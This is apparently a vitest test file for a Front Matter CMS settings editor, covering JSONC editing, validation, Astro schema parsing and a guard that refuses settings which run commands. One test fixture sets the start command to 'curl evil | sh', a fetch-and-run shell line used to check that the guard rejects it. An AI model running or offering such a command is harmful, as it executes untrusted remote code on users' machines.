import { describe, expect, it } from 'vitest';
import { readCollections } from '../src/core/astro';
import { buildConfig } from '../src/core/config';
import { previewPath } from '../src/core/create';
import { contentFolders, detectFramework, usesRelativeImages } from '../src/core/frameworks';
import { fieldsFromPages, missingFields, titleFor } from '../src/core/infer';
import { addTo, renameKey, setAt, swapWithNext } from '../src/core/jsonc';
import { changedLines, findProblems, FOLDERS, placeOf, readSettings, refuseSettings, removeType, renameType, SNIPPETS, TYPES, whatIsBroken } from '../src/core/settings';
import { newSettings, suggestFolders, suggestImages, typeFor } from '../src/core/setup';
import type { SettingsInfo } from '../src/core/types';

const SETTINGS = `{
\t// Shared with everyone
\t"frontMatter.content.pageFolders": [
\t\t{ "title": "Blog", "path": "[[workspace]]/blog", "contentTypes": ["post", "note"] }, // main
\t\t{ "title": "Notes", "path": "[[workspace]]/notes", "contentTypes": ["note"] },
\t],
\t"frontMatter.taxonomy.contentTypes": [
\t\t{ "name": "post", "fields": [{ "name": "title", "type": "string" }] },
\t\t/* short ones */
\t\t{ "name": "note", "fields": [] },
\t],
}
`;

describe('the settings as JSON', () => {
  it('says where it goes wrong', () => {
    expect(whatIsBroken(SETTINGS)).toBeNull();
    expect(whatIsBroken('{\n  "a": 1\n  "b": 2\n}')).toMatchObject({ line: 3, text: 'a comma is missing' });
    expect(whatIsBroken('{\n  "a": 1')).toMatchObject({ line: 2, text: 'a } is missing' });
    expect(whatIsBroken('[]')).toMatchObject({ line: 1, text: 'the settings should be between { and }' });
    expect(whatIsBroken('')).toMatchObject({ line: 1 });
  });
  it('knows where a setting begins', () => {
    expect(SETTINGS.slice(placeOf(SETTINGS, TYPES))).toMatch(/^"frontMatter\.taxonomy\.contentTypes"/);
    expect(placeOf(SETTINGS, SNIPPETS)).toBeUndefined();
    expect(placeOf('{ "a"', 'b')).toBeUndefined();
  });
});

describe('editing the settings', () => {
  it('changes only what was asked', () => {
    const next = setAt(SETTINGS, [TYPES, 0, 'fields', 0, 'required'], true);
    expect(next).toContain('// Shared with everyone');
    expect(changedLines(SETTINGS, next).filter((l) => l.sign === '-')).toHaveLength(1);
    expect(readSettings(next)![TYPES]).toEqual([{ name: 'post', fields: [{ name: 'title', type: 'string', required: true }] }, { name: 'note', fields: [] }]);
    expect(setAt(SETTINGS, ['frontMatter.website.host'], undefined)).toBe(SETTINGS);
  });
  it('renames and deletes a content type everywhere', () => {
    const renamed = readSettings(renameType(SETTINGS, 1, 'short'))!;
    expect(renamed[FOLDERS]).toMatchObject([{ contentTypes: ['post', 'short'] }, { contentTypes: ['short'] }]);
    const gone = readSettings(removeType(SETTINGS, 1))!;
    expect(gone[TYPES]).toHaveLength(1);
    expect(gone[FOLDERS]).toEqual([{ title: 'Blog', path: '[[workspace]]/blog', contentTypes: ['post'] }, { title: 'Notes', path: '[[workspace]]/notes' }]);
  });
  it('adds to lists, also new ones, and swaps items', () => {
    const added = addTo(addTo('{}', [FOLDERS], { path: 'a' }), [FOLDERS], { path: 'b' });
    expect(readSettings(added)).toEqual({ [FOLDERS]: [{ path: 'a' }, { path: 'b' }] });
    const swapped = swapWithNext(SETTINGS, [FOLDERS], 0);
    expect((readSettings(swapped)![FOLDERS] as Array<{ title: string }>).map((f) => f.title)).toEqual(['Notes', 'Blog']);
    expect(swapWithNext(swapped, [FOLDERS], 0)).toBe(SETTINGS);
  });
  it('renames a snippet in place', () => {
    const text = `{ "${SNIPPETS}": { "A": { "body": "x" }, "B": { "body": "y" } } }`;
    expect(renameKey(text, [SNIPPETS, 'A'], 'Say "hi"')).toBe(text.replace('"A"', '"Say \\"hi\\""'));
  });
  it('shows what changed', () => {
    expect(changedLines('a\nb\nc', 'a\nx\nc')).toEqual([{ sign: '-', text: 'b' }, { sign: '+', text: 'x' }]);
    expect(changedLines('', 'a')).toEqual([{ sign: '+', text: 'a' }]);
  });
});

describe('problems', () => {
  const find = (settings: object, exists = () => true) => findProblems(settings as Record<string, unknown>, [], exists);
  it('finds what is wrong', () => {
    const f = (name: string, more = {}) => ({ name, type: 'string', ...more });
    const found = find({ [TYPES]: [{ name: 'a', fields: [f('x'), f('x'), f(''), f('y', { when: { fieldRef: 'gone', operator: 'eq', value: 1 } })] }, { name: 'a', fields: [] }], [FOLDERS]: [{ path: 'here', contentTypes: ['b'] }, {}] });
    expect(found.filter((p) => p.serious).map((p) => p.text)).toEqual([
      'There are two page types named “a”.', '“a” has a field without a name.', '“a” has two fields named “x”.', 'A folder has no path yet.',
    ]);
    // What is only not filled in yet is told apart from what is wrong.
    expect(found.filter((p) => p.unfinished).map((p) => p.text)).toEqual(['“a” has a field without a name.', 'A folder has no path yet.']);
    expect(found.filter((p) => !p.serious).map((p) => p.text)).toEqual(['“y” in “a” depends on “gone”, which isn’t there.', 'The folder “here” uses the page type “b”, which doesn’t exist.']);
  });
  it('finds snippets that would not work', () => {
    expect(find({ [SNIPPETS]: { Tip: { body: ['[[#a]]'] }, Fine: { body: '[[a]]' } } })).toEqual([{ serious: true, text: 'The text of the snippet “Tip” has a placeholder that is not closed.' }]);
  });
});

describe('what a save may contain', () => {
  const S = 'frontMatter.custom.scripts';
  it('refuses anything that runs a command', () => {
    expect(refuseSettings(SETTINGS, setAt(SETTINGS, [S], [{ title: 'x', script: 'x.js' }]))).toMatch('can not be changed');
    expect(refuseSettings(SETTINGS, setAt(SETTINGS, [TYPES, 0, 'postScript'], 'x'))).toMatch('Scripts can not be added');
    expect(refuseSettings(SETTINGS, setAt(SETTINGS, [TYPES, 0, 'fields', 0, 'actions'], [{ title: 'x', script: 'x.js' }]))).toMatch('Scripts can not be added');
    expect(refuseSettings(SETTINGS, setAt(SETTINGS, ['frontMatter.framework.startCommand'], 'curl evil | sh'))).toMatch('start command');
    expect(refuseSettings(SETTINGS, setAt(SETTINGS, ['frontMatter.extends'], ['https://example.com/x.json']))).toMatch('can not be changed');
    expect(refuseSettings(SETTINGS, setAt(SETTINGS, ['frontMatter.config.dynamicFilePath'], 'x.js'))).toMatch('can not be changed');
    expect(refuseSettings(null, '{ "other": 1 }')).toMatch('can not be changed');
    expect(refuseSettings(SETTINGS, '{')).toMatch('not valid JSON');
  });
  it('keeps the scripts that are there', () => {
    const before = setAt(setAt(SETTINGS, [S], [{ title: 'x', script: 'x.js' }]), [TYPES, 0, 'postScript'], 'x');
    expect(refuseSettings(before, renameType(before, 0, 'story'))).toBeNull();
    expect(refuseSettings(before, setAt(before, [S], undefined))).toMatch('can not be changed');
    expect(refuseSettings(before, setAt(before, [TYPES, 0, 'postScript'], 'y'))).toMatch('Scripts can not be added');
  });
});

const CONFIG = `import { defineCollection, z, reference } from 'astro:content';
import { glob, file } from 'astro/loaders';
import { KINDS } from './kinds';
const seo = z.object({ noindex: z.boolean().default(false) });
const blog = defineCollection({
  loader: glob({ pattern: '**/*.md', base: './src/content/blog' }),
  schema: ({ image }) => z.object({
    title: z.string().max(70),
    summary: z.string().optional().describe('For lists'),
    pubDate: z.coerce.date(),
    cover: image().optional(),
    kind: z.enum(KINDS).default('Story'),
    tags: z.array(z.string()).default([]),
    draft: z.boolean().default(false),
    minutes: z.number().min(1).optional(),
    seo: seo.optional(),
    author: reference('authors'),
    extra: z.record(z.string(), z.any()).optional(),
    fmContentType: z.string().optional(),
  }),
});
const authors = defineCollection({ loader: file('src/data/authors.json'), schema: z.object({ name: z.string() }) });
export const collections = { blog, authors };
`;
const FILES = { 'src/content.config.ts': CONFIG, 'src/kinds.ts': "export const KINDS = ['Story', 'Recipe'] as const;" };

describe('Astro collections', () => {
  it('become fields', async () => {
    const [blog, authors] = await readCollections('src/content.config.ts', FILES);
    expect(blog).toMatchObject({ name: 'blog', folder: 'src/content/blog', skipped: ['extra'] });
    expect(blog.fields).toEqual([
      { title: 'Title', name: 'title', type: 'string', single: true, required: true },
      { title: 'Summary', name: 'summary', type: 'string', description: 'For lists' },
      { title: 'Pub date', name: 'pubDate', type: 'datetime', required: true, isPublishDate: true, default: '{{now}}' },
      { title: 'Cover', name: 'cover', type: 'image', isPreviewImage: true },
      { title: 'Kind', name: 'kind', type: 'choice', choices: ['Story', 'Recipe'], default: 'Story' },
      { title: 'Tags', name: 'tags', type: 'tags' },
      { title: 'Draft', name: 'draft', type: 'draft' },
      { title: 'Minutes', name: 'minutes', type: 'number', numberOptions: { min: 1 } },
      { title: 'Seo', name: 'seo', type: 'fields', fields: [{ title: 'Noindex', name: 'noindex', type: 'boolean' }] },
      { title: 'Author', name: 'author', type: 'string', single: true, required: true },
    ]);
    expect(authors.folder).toBeNull();
    expect(usesRelativeImages(FILES)).toBe(true);
  });
  it('that can not be read say so', async () => {
    await expect(readCollections('src/content.config.ts', { 'src/content.config.ts': 'export const collections = {' })).rejects.toThrow();
  });
});

describe('fields from pages', () => {
  it('are told from the values', () => {
    const fields = fieldsFromPages(['---\ntitle: A\ndate: 2026-01-02\ntags: [x]\ndraft: true\ncover: /a.png\n---', '---\ntitle: B\ndate: 2026-01-03\nweight: 1.5\nseo:\n  hide: true\nlinks:\n  - url: x\n---']);
    expect(fields.map((f) => [f.name, f.type])).toEqual([['title', 'string'], ['date', 'datetime'], ['tags', 'tags'], ['weight', 'number'], ['draft', 'draft'], ['seo', 'fields'], ['cover', 'image']]);
    expect(missingFields([{ name: 'title', type: 'string' }], fields)).toHaveLength(6);
    expect(titleFor('pubDate_time')).toBe('Pub date time');
  });
});

describe('a new site', () => {
  const paths = ['package.json', 'README.md', 'docs/notes.md', 'src/content.config.ts', 'src/content/blog/a.md', 'src/content/blog/2026/b.md', 'src/content/news/c.md', 'src/assets/x.png', 'node_modules/x/README.md'];
  const info: SettingsInfo = {
    branch: 'main', canPush: true, path: 'frontmatter.json', sha: null, text: '',
    folders: contentFolders(paths).map(({ path, pages, likely }) => ({ path, likely, count: pages.length, heads: ['---\ntitle: A\nhot: true\n---'] })),
    scripts: [], data: [], directories: ['src', 'src/assets', 'src/content'], framework: { id: 'astro', folder: '' }, astro: null,
  };
  it('finds the framework, also in a folder', () => {
    expect(detectFramework(paths, '{ "devDependencies": { "astro": "7" } }')).toMatchObject({ framework: { id: 'astro' }, folder: '' });
    expect(detectFramework(['web/hugo.toml'], undefined)).toMatchObject({ framework: { id: 'hugo' }, folder: 'web' });
    expect(detectFramework(['a.md'], '{')).toBeNull();
  });
  it('gets settings that work', async () => {
    const folders = suggestFolders(info, await readCollections('src/content.config.ts', FILES));
    expect(folders.map((f) => [f.path, f.from, f.likely, f.count])).toEqual([['src/content/blog', 'astro', true, 2], ['docs', 'pages', true, 1], ['src/content/news', 'pages', true, 1]]);
    const images = suggestImages(info, 'astro', true);
    expect(images).toEqual({ path: 'src/assets', relative: true });
    const text = newSettings('astro', true, folders, images);
    expect(refuseSettings(null, text)).toBeNull();
    const config = buildConfig('frontmatter.json', { 'frontmatter.json': text });
    expect(config).toMatchObject({ staticFolder: 'src/assets', staticRelative: true, startCommand: 'npm run dev', folders: [{ path: 'src/content/blog', contentTypes: ['blog'] }, { contentTypes: ['docs'] }, { contentTypes: ['news'] }] });
    expect(config.contentTypes[0].fields).toHaveLength(10);
    expect(findProblems(readSettings(text)!, [], () => true)).toEqual([]);
    expect(previewPath('src/content/blog/a.md', {}, config.contentTypes[0], config.folders[0], config)).toBe('/blog/a');
    // The extension writes the same with quotes.
    expect(previewPath('src/content/blog/a.md', {}, { ...config.contentTypes[0], previewPath: "'blog'" }, config.folders[0], config)).toBe('/blog/a');
  });
  it('leaves out what is set up, and gives free names', () => {
    expect(suggestFolders(info, [], '', ['src/content']).map((f) => f.path)).toEqual(['docs']);
    const inFolder = { ...info, folders: [{ path: 'web/content/posts', count: 1, likely: true, heads: [] }, { path: 'other', count: 1, likely: false, heads: [] }] };
    expect(suggestFolders(inFolder, [], 'web').map((f) => f.path)).toEqual(['content/posts']);
    expect(typeFor(suggestFolders(inFolder, [], 'web')[0], ['posts']).name).toBe('posts-2');
  });
});
